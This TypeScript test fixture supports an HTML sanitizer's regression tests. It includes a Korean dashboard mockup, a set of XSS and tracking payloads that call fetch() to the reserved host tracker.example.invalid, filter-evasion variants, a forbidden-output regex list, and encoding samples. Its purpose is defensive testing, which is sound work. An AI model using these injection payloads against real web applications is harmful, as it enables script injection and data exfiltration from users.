/**
 * HTML 정화 회귀 표본(TRD §6-1-2 (7), DEV_DESIGN 6-8-3 T-05·T-06). 실측 테스트(preview-html-real)와 실브라우저 확인(ego-browser — 외부 주소를
 * 127.0.0.1 TCP 카나리아로 바꿔 씀)이 같은 생성 코드를 쓴다. 외부 주소 기본값은 예약 도메인(.invalid)뿐.
 */
const EXT = 'https://tracker.example.invalid';

/** 운영에서 깨진 유형(현대 CSS 목업): flex·grid·position absolute/fixed·CSS 변수·<dialog open> 카드·표·시스템 글꼴(웹폰트 0). */
export function modernCssMockup(): string {
  return `<!doctype html>
<html lang="ko"><head><meta charset="utf-8"><title>현대 CSS 목업</title>
<style>
:root { --accent: #3b6fd8; --muted: #6b7280; --radius: 12px; --gap: 16px; }
* { box-sizing: border-box; }
body { margin: 0; font-family: system-ui, -apple-system, "Apple SD Gothic Neo", "Noto Sans KR", sans-serif; background: #f3f4f6; color: #111827; }
.topbar { position: fixed; top: 0; left: 0; right: 0; height: 48px; display: flex; align-items: center; justify-content: space-between; padding: 0 var(--gap); background: var(--accent); color: #fff; z-index: 10; }
.page { padding: 72px var(--gap) var(--gap); display: grid; grid-template-columns: 220px 1fr; gap: var(--gap); }
.side { display: flex; flex-direction: column; gap: 8px; }
.side a { padding: 8px 12px; border-radius: 8px; background: #fff; color: var(--muted); }
.cards { display: grid; grid-template-columns: repeat(3, minmax(0, 1fr)); gap: var(--gap); }
.card { position: relative; background: #fff; border-radius: var(--radius); padding: var(--gap); box-shadow: 0 1px 3px rgba(0,0,0,.12); min-height: 120px; }
.card .badge { position: absolute; top: 12px; right: 12px; padding: 2px 8px; border-radius: 999px; background: color-mix(in srgb, var(--accent) 15%, white); color: var(--accent); font-size: 12px; }
.card h3 { margin: 0 0 8px; font-size: 16px; }
.stage { position: relative; height: 260px; margin-top: var(--gap); background: repeating-linear-gradient(45deg, #e5e7eb 0 10px, #f9fafb 10px 20px); border-radius: var(--radius); }
dialog { position: absolute; inset: 40px auto auto 50%; transform: translateX(-50%); width: 360px; border: 0; border-radius: var(--radius); padding: 20px; box-shadow: 0 12px 32px rgba(0,0,0,.25); }
dialog .actions { display: flex; justify-content: flex-end; gap: 8px; margin-top: 16px; }
dialog button { padding: 6px 14px; border-radius: 8px; border: 1px solid #d1d5db; background: #fff; }
dialog button.primary { background: var(--accent); border-color: var(--accent); color: #fff; }
table { width: 100%; border-collapse: collapse; margin-top: var(--gap); background: #fff; }
th, td { border: 1px solid #e5e7eb; padding: 8px 10px; text-align: left; }
th { background: #f9fafb; }
</style></head>
<body>
<header class="topbar"><strong>프로젝트 대시보드</strong><span>2026-12-10</span></header>
<div class="page">
  <nav class="side"><a href="#a">개요</a><a href="#b">일정</a><a href="#c">리스크</a></nav>
  <main>
    <section class="cards">
      <article class="card"><span class="badge">진행</span><h3>디자인 시안</h3><p>카드 그리드·배지 위치가 겹치지 않아야 합니다.</p></article>
      <article class="card"><span class="badge">대기</span><h3>API 계약</h3><p>flex·grid·CSS 변수를 그대로 씁니다.</p></article>
      <article class="card"><span class="badge">완료</span><h3>QA 계획</h3><p>한글 본문 줄바꿈 확인용 문장입니다.</p></article>
    </section>
    <div class="stage">
      <dialog open><h3>변경 사항을 저장할까요?</h3><p>저장하지 않으면 편집한 내용이 사라집니다.</p>
        <div class="actions"><button type="button">취소</button><button type="button" class="primary">저장</button></div></dialog>
    </div>
    <table><thead><tr><th>항목</th><th>담당</th><th>상태</th></tr></thead>
      <tbody><tr><td>목업 렌더</td><td>개발</td><td>확인 중</td></tr><tr><td>정화 회귀</td><td>보안</td><td>대기</td></tr></tbody></table>
  </main>
</div>
</body></html>
`;
}

/** 공격 표본(T-05·T-06). base = 외부 주소(브라우저 확인에서는 127.0.0.1 카나리아). 표식 「SCRIPT-RAN」은 스크립트가 실행되면 본문에 생긴다. */
export function attackSamples(base: string = EXT) {
  const b = base;
  return Object.freeze({
    script: `<p>본문</p><script>document.body.append("SCRIPT-RAN");fetch("${b}/s")</script><SCRIPT SRC="${b}/x.js"></SCRIPT>`,
    onHandlers: `<body onload="fetch('${b}/onload')"><img src="data:image/png;base64,AAAA" onerror="fetch('${b}/onerror')"><p onclick="x()" OnMouseOver="y()">핸들러</p></body>`,
    javascriptUrl: `<a href="javascript:fetch('${b}/js')">js 링크</a><a href="&#106;avascript:alert(1)">엔티티 링크</a><a href=" JaVaScRiPt:alert(1)">공백 링크</a>`,
    anchor: `<a href="${b}/click" target="_top" ping="${b}/ping">외부 링크(클릭해도 탐색 0)</a>`,
    linkHints: `<link rel="preconnect" href="${b}"><link rel="dns-prefetch" href="${b}"><link rel="stylesheet" href="${b}/a.css"><link rel="prefetch" href="${b}/p">`,
    metaRefresh: `<meta http-equiv="refresh" content="0;url=${b}/refresh"><meta http-equiv="Content-Security-Policy" content="default-src *"><p>meta</p>`,
    base: `<base href="${b}/"><a href="rel">상대 링크</a><img src="rel.png">`,
    nestedIframe: `<iframe src="${b}/frame"></iframe><frameset><frame src="${b}/f"></frameset><object data="${b}/o"></object><embed src="${b}/e">`,
    images: `<img src="${b}/pixel.png"><img src="file:///etc/passwd"><img src="//tracker.example.invalid/p.png"><img srcset="${b}/1x.png 1x"><img src="rel.png"><img src="data:image/svg+xml,<svg></svg>"><img src=" data:image/png;base64,iVBORw0KGgo= "><picture><source srcset="${b}/s.png"></picture><video poster="${b}/poster.png"></video><table background="${b}/bg.png"><tr><td>표</td></tr></table>`,
    cssUrls: `<style>@import url(${b}/i.css);@import "${b}/j.css";@font-face{font-family:w;src:url(${b}/f.woff2)}.a{background:url(${b}/bg.png)}.b{background-image:image-set("${b}/a.png" 1x)}.c{background:u\\72 l(${b}/esc.png)}.d{background:URL( '${b}/up.png' )}.e{behavior:url(${b}/x.htc);-moz-binding:url(${b}/b.xml)}.f{width:expression(alert(1))}.g{background:url(data:image/png;base64,AAAA)}</style><p style="background:url(${b}/inline.png);color:red">인라인</p>`,
    svg: `<svg><script>fetch("${b}/svg")</script><a xlink:href="${b}/x"><text>svg 링크</text></a><image href="${b}/i.png"/><use href="${b}/u.svg#a"/></svg>`,
    form: `<form action="${b}/submit" method="post"><input name="q" value="v"><input type="image" src="${b}/btn.png"><button formaction="${b}/fa">보내기</button></form>`,
    caseEntityComment: `<ScRiPt>fetch("${b}/case")</sCrIpT><img sr<!-- -->c="${b}/c.png"><a hr&#x65;f="${b}/ent">엔티티 속성</a><scr<!-- x -->ipt>fetch("${b}/split")</script><<script>script>alert(1)<</script>/script>`,
    mathMxss: `<math><mtext><table><mglyph><style><!--</style><img src="${b}/mx.png" onerror="fetch('${b}/mx')">`,
    noscriptTemplate: `<noscript><img src="${b}/ns.png"></noscript><template><img src="${b}/tpl.png"></template><textarea><img src="${b}/ta.png"></textarea><title><img src="${b}/t.png"></title>`,
    bodyBackground: `<body background="file:///usr/share/pixmaps/debian-logo.png" bgcolor="#ffffff"><p>배경 이미지 표본</p></body>`,
  });
}

/** 정화 출력에 남으면 안 되는 것(외부 URL·스크립트·위험 요소). */
export const FORBIDDEN_OUTPUT: readonly RegExp[] = Object.freeze([
  /<script/i,
  /\son[a-z]+\s*=/i,
  /javascript:/i,
  /\b(?:https?|ftp|file):/i,
  /(?:src|href|url\()\s*=?\s*["']?\s*\/\//i,
  /\s(?:href|srcset|ping|background|poster|formaction|action|xlink:href|data)\s*=/i,
  /<(?:link|meta\s+http-equiv|base|iframe|frame|frameset|object|embed|svg|math|form|template|noscript|title|picture|source|video)\b/i,
  /@import/i,
  /@font-face/i,
  /image-set\(/i,
  /expression\(/i,
  /url\((?!"data:image\/(?:png|jpeg|gif|webp)[;,])/i,
  /tracker\.example\.invalid/i,
  /SCRIPT-RAN/,
]);

/** EUC-KR 선언 HTML — 본문 「EUC-KR 표본: 한글 가나다」(Node에는 EUC-KR 인코더가 없어 고정 바이트). */
export function eucKrHtml(): Buffer {
  const head = Buffer.from('<html><head><meta http-equiv="Content-Type" content="text/html; charset=euc-kr"></head><body><p>EUC-KR ', 'latin1');
  const body = Buffer.from('c7a5babb3a20c7d1b1db20b0a1b3aab4d9', 'hex');
  return Buffer.concat([head, body, Buffer.from('</p></body></html>', 'latin1')]);
}

export const bomHtml = (): Buffer => Buffer.concat([Buffer.from([0xef, 0xbb, 0xbf]), Buffer.from('<html><body><p>UTF-8 BOM 표본: 한글 라마바</p></body></html>', 'utf8')]);
